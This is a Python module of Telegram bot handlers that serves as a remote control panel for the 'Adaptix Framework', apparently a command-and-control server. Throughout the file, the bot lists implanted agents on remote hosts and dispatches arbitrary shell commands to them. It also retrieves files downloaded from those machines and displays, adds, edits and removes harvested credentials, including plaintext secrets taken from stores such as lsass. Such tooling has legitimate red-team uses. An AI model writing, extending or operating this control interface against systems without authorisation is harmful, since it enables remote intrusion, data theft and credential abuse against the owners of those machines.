from __future__ import annotations

import base64
import logging
from typing import Any

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import ContextTypes, ConversationHandler

from .api import AdaptixApi
from .config import Settings
from .state import (
    CHAT_SEND_MSG,
    CREDS_ADD_HOST,
    CREDS_ADD_PASSWORD,
    CREDS_ADD_REALM,
    CREDS_ADD_STORAGE,
    CREDS_ADD_TAG,
    CREDS_ADD_TYPE,
    CREDS_ADD_USERNAME,
    CREDS_EDIT_FIELD,
    CREDS_EDIT_VALUE,
    CREDS_PICK_EDIT,
    CREDS_PICK_REMOVE,
    DOWNLOAD_PICK_FILE,
    EXEC_CMDLINE,
    EXEC_PICK_AGENT,
    MAIN_MENU,
    TASK_LIST_LIMIT,
    TASK_PICK_AGENT,
    BotState,
)
from .utils import (
    agent_label,
    back_kb,
    cancel_kb,
    chunks,
    fmt_ts,
    main_menu_kb,
    make_agent_kb,
    make_list_kb,
    send_long,
)


logger = logging.getLogger(__name__)
EDITABLE_CRED_FIELDS = ["username", "password", "realm", "type", "tag", "storage", "host"]


def _deps(ctx: ContextTypes.DEFAULT_TYPE) -> tuple[Settings, BotState, AdaptixApi]:
    settings = ctx.application.bot_data["settings"]
    state = ctx.application.bot_data["state"]
    api = ctx.application.bot_data["api"]
    return settings, state, api


def _is_allowed(user_id: int, settings: Settings) -> bool:
    return not settings.allowed_user_ids or user_id in settings.allowed_user_ids


async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    settings, _, _ = _deps(ctx)
    if not _is_allowed(update.effective_user.id, settings):
        await update.message.reply_text("⛔ Unauthorized.")
        return ConversationHandler.END

    await update.message.reply_text(
        "🛡️ <b>Adaptix Framework Bot</b>\n\nChoose an action:",
        reply_markup=main_menu_kb(),
        parse_mode="HTML",
    )
    return MAIN_MENU


async def main_menu_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    await q.edit_message_text(
        "🛡️ <b>Adaptix Framework Bot</b>\n\nChoose an action:",
        reply_markup=main_menu_kb(),
        parse_mode="HTML",
    )
    return MAIN_MENU


async def cancel_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()
    state.pending.pop(update.effective_user.id, None)
    await q.edit_message_text(
        "↩️ Cancelled.\n\n🛡️ <b>Adaptix Framework Bot</b>\n\nChoose an action:",
        reply_markup=main_menu_kb(),
        parse_mode="HTML",
    )
    return MAIN_MENU


async def relogin_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()
    user_id = update.effective_user.id

    state.sessions.pop(user_id, None)
    state.cache.pop(user_id, None)

    token = await api.ensure_token(user_id)
    if token:
        await q.edit_message_text("✅ Re-authenticated successfully.", reply_markup=back_kb())
    else:
        await q.edit_message_text("❌ Login failed. Check ADAPTIX_USER and ADAPTIX_PASS.", reply_markup=back_kb())
    return MAIN_MENU


async def chat_send_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    await q.edit_message_text(
        "💬 <b>Send Chat Message</b>\n\nType the message to send to the operator chat:",
        reply_markup=cancel_kb(),
        parse_mode="HTML",
    )
    return CHAT_SEND_MSG


async def chat_send_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    user_id = update.effective_user.id

    token = await api.ensure_token(user_id)
    if not token:
        await update.message.reply_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    result = await api.post("/chat/send", {"message": update.message.text.strip()}, token)
    status = "✅ Message sent!" if result.get("ok", True) else f"❌ {result.get('message', 'Error')}"
    await update.message.reply_text(status, reply_markup=back_kb())
    return MAIN_MENU


async def agent_list_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching agents...")
    agents = await api.fetch_agents(user_id, token)
    if not agents:
        await q.edit_message_text("ℹ️ No agents found.", reply_markup=back_kb())
        return MAIN_MENU

    os_map = {0: "❓", 1: "🪟", 2: "🐧", 3: "🍎"}
    lines = [f"🤖 <b>Agents ({len(agents)})</b>\n"]
    for agent in agents:
        elevated = "👑 " if agent.get("a_elevated") else ""
        imp = agent.get("a_impersonated", "")
        imp_str = f" → <i>{imp}</i>" if imp else ""
        lines.append(
            f"{os_map.get(agent.get('a_os', 0), '❓')} {elevated}"
            f"<b>{agent.get('a_computer', '?')}</b> ({agent.get('a_username', '?')}{imp_str})\n"
            f"  🆔 <code>{agent.get('a_id', '?')}</code>\n"
            f"  🌐 {agent.get('a_external_ip', '?')} / {agent.get('a_internal_ip', '?')}\n"
            f"  ⚙️ {agent.get('a_process', '?')} PID:{agent.get('a_pid', '?')}  "
            f"{'[ELEVATED]' if agent.get('a_elevated') else ''}\n"
            f"  💤 Sleep:{agent.get('a_sleep', '?')}s  Jitter:{agent.get('a_jitter', '?')}%\n"
            f"  🏷️ {agent.get('a_tags') or '-'}  Last:{fmt_ts(agent.get('a_last_tick'))}\n"
        )

    text = "\n".join(lines)
    await q.edit_message_text(text[:4096], reply_markup=back_kb(), parse_mode="HTML")
    if len(text) > 4096:
        for part in chunks(text[4096:]):
            await q.message.reply_text(part, parse_mode="HTML")
    return MAIN_MENU


async def task_list_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching agents…")
    agents = await api.fetch_agents(user_id, token)
    if not agents:
        await q.edit_message_text("ℹ️ No agents available.", reply_markup=back_kb())
        return MAIN_MENU

    kb = make_agent_kb(agents, "taskagent_")
    await q.edit_message_text(
        "📋 <b>List Tasks</b>\n\nStep 1/2 — Pick an agent:",
        reply_markup=kb,
        parse_mode="HTML",
    )
    return TASK_PICK_AGENT


async def task_pick_agent_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    agent_id = q.data.replace("taskagent_", "")
    agent = (state.cache.get(user_id, {}).get("agents") or {}).get(agent_id, {})
    label = agent_label(agent) if agent else agent_id
    state.pending[user_id] = {"agent_id": agent_id, "agent_label": label}

    await q.edit_message_text(
        f"✅ Agent: <b>{label}</b>\n\n"
        "Step 2/2 — How many tasks? (1-1000, default <b>1</b>)\n"
        "Send a number or /skip for default:",
        reply_markup=cancel_kb(),
        parse_mode="HTML",
    )
    return TASK_LIST_LIMIT


async def task_list_skip(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    user_id = update.effective_user.id

    if user_id not in state.pending:
        await update.message.reply_text("ℹ️ Use /start to begin.", reply_markup=back_kb())
        return MAIN_MENU

    state.pending[user_id]["limit"] = 1
    return await _do_fetch_tasks(update, ctx, user_id)


async def task_list_limit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    user_id = update.effective_user.id
    raw = update.message.text.strip()

    try:
        limit = int(raw)
        if not (1 <= limit <= 1000):
            raise ValueError
    except ValueError:
        await update.message.reply_text("❌ Enter a number between 1 and 1000.", reply_markup=cancel_kb())
        return TASK_LIST_LIMIT

    state.pending[user_id]["limit"] = limit
    return await _do_fetch_tasks(update, ctx, user_id)


async def _do_fetch_tasks(update: Update, ctx: ContextTypes.DEFAULT_TYPE, user_id: int) -> int:
    _, state, api = _deps(ctx)
    token = await api.ensure_token(user_id)
    if not token:
        await update.message.reply_text("❌ Not authenticated.", reply_markup=back_kb())
        state.pending.pop(user_id, None)
        return MAIN_MENU

    p = state.pending.pop(user_id, {})
    agent_id = p.get("agent_id", "")
    label = p.get("agent_label", agent_id)
    limit = p.get("limit", 1)

    await update.message.reply_text(
        f"⏳ Fetching <b>{limit}</b> task(s) for <b>{label}</b>...",
        parse_mode="HTML",
    )
    data = await api.get("/agent/task/list", token, params={"agent_id": agent_id, "limit": limit, "offset": 0})

    if isinstance(data, dict) and not data.get("ok", True):
        await update.message.reply_text(f"❌ {data.get('message', 'Error')}", reply_markup=back_kb())
        return MAIN_MENU

    tasks = data if isinstance(data, list) else (data.get("tasks") or [])
    if not tasks:
        await update.message.reply_text("ℹ️ No tasks found.", reply_markup=back_kb())
        return MAIN_MENU

    msg_map = {5: "ℹ️", 6: "❌", 7: "✅"}
    lines = [f"📋 <b>Tasks for {label} ({len(tasks)})</b>\n"]
    for task in tasks:
        icon = msg_map.get(task.get("a_msg_type", 5), "ℹ️")
        done = "✅" if task.get("a_completed") else "⏳"
        output = task.get("a_text", "") or ""
        lines.append(
            f"{done} {icon} <b>{task.get('a_cmdline', '?')}</b>\n"
            f"  🆔 <code>{task.get('a_id', '?')}</code>\n"
            f"  👤 {task.get('a_user', '?')} @ {task.get('a_computer', '?')}\n"
            f"  📅 {fmt_ts(task.get('a_start_time'))} → {fmt_ts(task.get('a_finish_time'))}\n"
            f"  📝 {task.get('a_message', '') or ''}\n"
            + (f"  <pre>{output[:3000]}</pre>\n" if output else "")
        )

    await send_long(update.message, "\n".join(lines), parse_mode="HTML", reply_markup=back_kb())
    return MAIN_MENU


async def exec_cmd_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching agents…")
    agents = await api.fetch_agents(user_id, token)
    if not agents:
        await q.edit_message_text("ℹ️ No agents available.", reply_markup=back_kb())
        return MAIN_MENU

    kb = make_agent_kb(agents, "execagent_")
    await q.edit_message_text(
        "⚡ <b>Execute Command</b>\n\nStep 1/2 — Pick an agent:",
        reply_markup=kb,
        parse_mode="HTML",
    )
    return EXEC_PICK_AGENT


async def exec_pick_agent_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    agent_id = q.data.replace("execagent_", "")
    agent = (state.cache.get(user_id, {}).get("agents") or {}).get(agent_id, {})
    label = agent_label(agent) if agent else agent_id
    name = agent.get("a_name", "") if agent else ""
    state.pending[user_id] = {"agent_id": agent_id, "agent_label": label, "agent_name": name}

    await q.edit_message_text(
        f"✅ Agent: <b>{label}</b>\n\n"
        "Step 2/2 — Enter the full command line to execute:\n"
        "<i>(e.g. <code>shell whoami</code>)</i>",
        reply_markup=cancel_kb(),
        parse_mode="HTML",
    )
    return EXEC_CMDLINE


async def exec_cmdline_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await update.message.reply_text("❌ Not authenticated.", reply_markup=back_kb())
        state.pending.pop(user_id, None)
        return MAIN_MENU

    p = state.pending.pop(user_id, {})
    cmdline = update.message.text.strip()
    payload = {
        "id": p["agent_id"],
        "ui": False,
        "name": p.get("agent_name", ""),
        "cmdline": cmdline,
        "data": "",
        "ax_hook_id": "",
        "wait_answer": True,
    }

    await update.message.reply_text(
        f"⚡ Sending command to <b>{p['agent_label']}</b>...\n<code>{cmdline}</code>",
        parse_mode="HTML",
    )
    result = await api.post("/agent/command/execute", payload, token)
    if result.get("ok"):
        await update.message.reply_text("✅ Command dispatched successfully.", reply_markup=back_kb())
    else:
        await update.message.reply_text(f"❌ {result.get('message', 'Error')}", reply_markup=back_kb())
    return MAIN_MENU


async def download_list_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching downloads...")
    data = await api.get("/download/list", token)

    if isinstance(data, dict) and not data.get("ok", True):
        await q.edit_message_text(f"❌ {data.get('message', 'Error')}", reply_markup=back_kb())
        return MAIN_MENU

    downloads = data if isinstance(data, list) else (data.get("downloads") or [])
    state.cache.setdefault(user_id, {})["downloads"] = {dl["d_file_id"]: dl for dl in downloads}

    if not downloads:
        await q.edit_message_text("ℹ️ No downloads found.", reply_markup=back_kb())
        return MAIN_MENU

    lines = [f"📥 <b>Downloads ({len(downloads)})</b>\n"]
    for dl in downloads:
        recv = dl.get("d_recv_size", 0)
        total = dl.get("d_total_size", 0)
        pct = f"{int(recv / total * 100)}%" if total else "?"
        path = dl.get("d_remote_path", "?")
        filename = path.split("\\")[-1].split("/")[-1] or path
        lines.append(
            f"<b>{filename}</b>\n"
            f"  ID: <code>{dl.get('d_file_id', '?')}</code>\n"
            f"  Host: <code>{dl.get('d_computer', '?')}</code> (<code>{dl.get('d_user', '?')}</code>)\n"
            f"  Path: <code>{path}</code>\n"
            f"  Size: <code>{recv}/{total}</code> bytes ({pct}) Date: <code>{fmt_ts(dl.get('d_date'))}</code>\n"
        )

    text = "\n".join(lines)
    await q.edit_message_text(text[:4096], reply_markup=back_kb(), parse_mode="HTML")
    if len(text) > 4096:
        for part in chunks(text[4096:]):
            await q.message.reply_text(part, parse_mode="HTML")
    return MAIN_MENU


async def download_sync_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching downloads...")
    data = await api.get("/download/list", token)
    downloads = data if isinstance(data, list) else (data.get("downloads") or [])
    state.cache.setdefault(user_id, {})["downloads"] = {dl["d_file_id"]: dl for dl in downloads}

    finished = [dl for dl in downloads if dl.get("d_state") == 3]
    all_dl = finished if finished else downloads
    if not all_dl:
        await q.edit_message_text("ℹ️ No downloads available.", reply_markup=back_kb())
        return MAIN_MENU

    def dl_label(dl: dict[str, Any]) -> str:
        path = dl.get("d_remote_path", "?")
        filename = path.split("\\")[-1].split("/")[-1] or path
        recv = dl.get("d_recv_size", 0)
        total = dl.get("d_total_size", 0)
        pct = f"{int(recv / total * 100)}%" if total else "?"
        return f"{filename} [{pct}] - {dl.get('d_computer', '?')}"

    kb = make_list_kb(all_dl, dl_label, lambda dl: dl["d_file_id"], "syncfile_")
    await q.edit_message_text("🔄 <b>Sync Download</b>\n\nPick the file to retrieve:", reply_markup=kb, parse_mode="HTML")
    return DOWNLOAD_PICK_FILE


async def download_pick_file_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    file_id = q.data.replace("syncfile_", "")
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    dl = (state.cache.get(user_id, {}).get("downloads") or {}).get(file_id, {})
    path = dl.get("d_remote_path", file_id)
    filename = path.split("\\")[-1].split("/")[-1] or path

    await q.edit_message_text(f"⏳ Syncing {filename}...")
    result = await api.post("/download/sync", {"file_id": file_id}, token)

    if not result.get("ok", False):
        await q.edit_message_text(f"❌ {result.get('message', 'Error')}", reply_markup=back_kb())
        return MAIN_MENU

    content_b64 = result.get("content", "")
    out_filename = result.get("filename", filename)
    try:
        raw = base64.b64decode(content_b64)
        await q.message.reply_document(document=raw, filename=out_filename, caption=f"<code>{out_filename}</code> ({len(raw):,} bytes)", parse_mode="HTML")
        await q.message.reply_text("✅ File delivered.", reply_markup=back_kb())
    except Exception as exc:
        await q.message.reply_text(f"⚠️ Could not decode file: {exc}", reply_markup=back_kb())

    return MAIN_MENU


async def creds_list_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching credentials...")
    creds = await api.fetch_and_cache_creds(user_id, token)

    if not creds:
        await q.edit_message_text("ℹ️ No credentials stored.", reply_markup=back_kb())
        return MAIN_MENU

    lines = [f"🔑 <b>Credentials ({len(creds)})</b>\n"]
    for cred in creds:
        lines.append(
            f"User: <code>{cred.get('c_username', '?')}</code> @ <code>{cred.get('c_realm', '?')}</code>\n"
            f"  ID: <code>{cred.get('c_creds_id', '?')}</code>\n"
            f"  Type: <code>{cred.get('c_type', '?')}</code> Tag: <code>{cred.get('c_tag') or '-'}</code>\n"
            f"  Host: <code>{cred.get('c_host', '?')}</code> Storage: <code>{cred.get('d_storage', '?')}</code>\n"
            f"  Secret: <code>{cred.get('c_password', '') or '-'}</code>\n"
            f"  Date: <code>{fmt_ts(cred.get('d_date'))}</code>\n"
        )

    await send_long(q.message, "\n".join(lines), parse_mode="HTML", reply_markup=back_kb())
    return MAIN_MENU


async def creds_add_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()
    state.pending[update.effective_user.id] = {}
    await q.edit_message_text("➕ <b>Add Credentials</b>\n\nStep 1/7 - Username:", reply_markup=cancel_kb(), parse_mode="HTML")
    return CREDS_ADD_USERNAME


async def creds_add_username(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    state.pending[update.effective_user.id]["username"] = update.message.text.strip()
    await update.message.reply_text("Step 2/7 - Password:", reply_markup=cancel_kb())
    return CREDS_ADD_PASSWORD


async def creds_add_password(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    state.pending[update.effective_user.id]["password"] = update.message.text.strip()
    await update.message.reply_text("Step 3/7 - Realm (domain, or - to skip):", reply_markup=cancel_kb())
    return CREDS_ADD_REALM


async def creds_add_realm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    value = update.message.text.strip()
    state.pending[update.effective_user.id]["realm"] = "" if value == "-" else value
    await update.message.reply_text("Step 4/7 - Type (e.g. plaintext, hash, or - to skip):", reply_markup=cancel_kb())
    return CREDS_ADD_TYPE


async def creds_add_type(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    value = update.message.text.strip()
    state.pending[update.effective_user.id]["type"] = "" if value == "-" else value
    await update.message.reply_text("Step 5/7 - Tag (or - to skip):", reply_markup=cancel_kb())
    return CREDS_ADD_TAG


async def creds_add_tag(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    value = update.message.text.strip()
    state.pending[update.effective_user.id]["tag"] = "" if value == "-" else value
    await update.message.reply_text("Step 6/7 - Storage (e.g. lsass, or - to skip):", reply_markup=cancel_kb())
    return CREDS_ADD_STORAGE


async def creds_add_storage(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    value = update.message.text.strip()
    state.pending[update.effective_user.id]["storage"] = "" if value == "-" else value
    await update.message.reply_text("Step 7/7 - Host (computer name, or - to skip):", reply_markup=cancel_kb())
    return CREDS_ADD_HOST


async def creds_add_host(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    user_id = update.effective_user.id
    value = update.message.text.strip()
    state.pending[user_id]["host"] = "" if value == "-" else value

    token = await api.ensure_token(user_id)
    if not token:
        await update.message.reply_text("❌ Not authenticated.", reply_markup=back_kb())
        state.pending.pop(user_id, None)
        return MAIN_MENU

    result = await api.post("/creds/add", {"creds": [state.pending.pop(user_id)]}, token)
    if result.get("ok"):
        await update.message.reply_text("✅ Credentials added.", reply_markup=back_kb())
    else:
        await update.message.reply_text(f"❌ {result.get('message', 'Error')}", reply_markup=back_kb())
    return MAIN_MENU


async def creds_edit_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, _, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching credentials...")
    creds = await api.fetch_and_cache_creds(user_id, token)
    if not creds:
        await q.edit_message_text("ℹ️ No credentials to edit.", reply_markup=back_kb())
        return MAIN_MENU

    def cred_label(cred: dict[str, Any]) -> str:
        return f"{cred.get('c_username', '?')} @ {cred.get('c_realm', '?')} [{cred.get('c_type', '?')}] {cred.get('c_host', '?')}"

    kb = make_list_kb(creds, cred_label, lambda cred: cred["c_creds_id"], "editcred_")
    await q.edit_message_text("✏️ <b>Edit Credentials</b>\n\nPick credential to edit:", reply_markup=kb, parse_mode="HTML")
    return CREDS_PICK_EDIT


async def creds_pick_edit_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    cred_id = q.data.replace("editcred_", "")
    cred = (state.cache.get(user_id, {}).get("creds") or {}).get(cred_id, {})
    state.pending[user_id] = {"cred_id": cred_id, "cred_label": f"{cred.get('c_username', '?')} @ {cred.get('c_realm', '?')}"}

    field_rows = [
        [InlineKeyboardButton(field, callback_data=f"editfield_{field}") for field in EDITABLE_CRED_FIELDS[i : i + 2]]
        for i in range(0, len(EDITABLE_CRED_FIELDS), 2)
    ]
    field_rows.append([InlineKeyboardButton("❌ Cancel", callback_data="cancel")])

    await q.edit_message_text(
        f"Editing: {state.pending[user_id]['cred_label']}\n\nWhich field to update?",
        reply_markup=InlineKeyboardMarkup(field_rows),
    )
    return CREDS_EDIT_FIELD


async def creds_edit_field_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, _ = _deps(ctx)
    q = update.callback_query
    await q.answer()

    field = q.data.replace("editfield_", "")
    state.pending[update.effective_user.id]["field"] = field
    await q.edit_message_text(f"Enter new value for {field}:", reply_markup=cancel_kb())
    return CREDS_EDIT_VALUE


async def creds_edit_value(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    user_id = update.effective_user.id

    token = await api.ensure_token(user_id)
    if not token:
        await update.message.reply_text("❌ Not authenticated.", reply_markup=back_kb())
        state.pending.pop(user_id, None)
        return MAIN_MENU

    p = state.pending.pop(user_id, {})
    payload = {"cred_id": p["cred_id"], p["field"]: update.message.text.strip()}
    result = await api.post("/creds/edit", payload, token)
    if result.get("ok"):
        await update.message.reply_text("✅ Credential updated.", reply_markup=back_kb())
    else:
        await update.message.reply_text(f"❌ {result.get('message', 'Error')}", reply_markup=back_kb())
    return MAIN_MENU


def _remove_creds_kb(creds: list[dict[str, Any]], selected: set[str]) -> InlineKeyboardMarkup:
    rows = []
    for cred in creds:
        cred_id = cred["c_creds_id"]
        mark = "[x] " if cred_id in selected else "[ ] "
        label = f"{mark}{cred.get('c_username', '?')} @ {cred.get('c_realm', '?')} {cred.get('c_host', '?')}"
        rows.append([InlineKeyboardButton(label[:60], callback_data=f"rmcred_{cred_id}")])

    action_row = []
    if selected:
        action_row.append(InlineKeyboardButton(f"Remove {len(selected)} selected", callback_data="rmcred_confirm"))
    action_row.append(InlineKeyboardButton("❌ Cancel", callback_data="cancel"))
    rows.append(action_row)
    return InlineKeyboardMarkup(rows)


async def creds_remove_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    token = await api.ensure_token(user_id)
    if not token:
        await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
        return MAIN_MENU

    await q.edit_message_text("⏳ Fetching credentials...")
    creds = await api.fetch_and_cache_creds(user_id, token)
    if not creds:
        await q.edit_message_text("ℹ️ No credentials to remove.", reply_markup=back_kb())
        return MAIN_MENU

    state.pending[user_id] = {"remove_selected": set(), "creds_list": creds}
    kb = _remove_creds_kb(creds, set())
    await q.edit_message_text("🗑️ <b>Remove Credentials</b>\n\nTap to select, then press Remove:", reply_markup=kb, parse_mode="HTML")
    return CREDS_PICK_REMOVE


async def creds_pick_remove_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    _, state, api = _deps(ctx)
    q = update.callback_query
    await q.answer()

    user_id = update.effective_user.id
    cred_id = q.data.replace("rmcred_", "")

    if cred_id == "confirm":
        token = await api.ensure_token(user_id)
        if not token:
            await q.edit_message_text("❌ Not authenticated.", reply_markup=back_kb())
            state.pending.pop(user_id, None)
            return MAIN_MENU

        selected = list(state.pending.get(user_id, {}).get("remove_selected", set()))
        state.pending.pop(user_id, None)
        result = await api.post("/creds/remove", {"cred_id_array": selected}, token)
        if result.get("ok"):
            await q.edit_message_text(f"✅ Removed {len(selected)} credential(s).", reply_markup=back_kb())
        else:
            await q.edit_message_text(f"❌ {result.get('message', 'Error')}", reply_markup=back_kb())
        return MAIN_MENU

    p = state.pending.setdefault(user_id, {"remove_selected": set(), "creds_list": []})
    selected = p["remove_selected"]
    if cred_id in selected:
        selected.discard(cred_id)
    else:
        selected.add(cred_id)

    kb = _remove_creds_kb(p["creds_list"], selected)
    await q.edit_message_reply_markup(reply_markup=kb)
    return CREDS_PICK_REMOVE


async def error_handler(update: object, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    logger.error("Unhandled exception", exc_info=ctx.error)
    if isinstance(update, Update) and update.effective_message:
        await update.effective_message.reply_text(f"⚠️ An error occurred: {ctx.error}", reply_markup=back_kb())
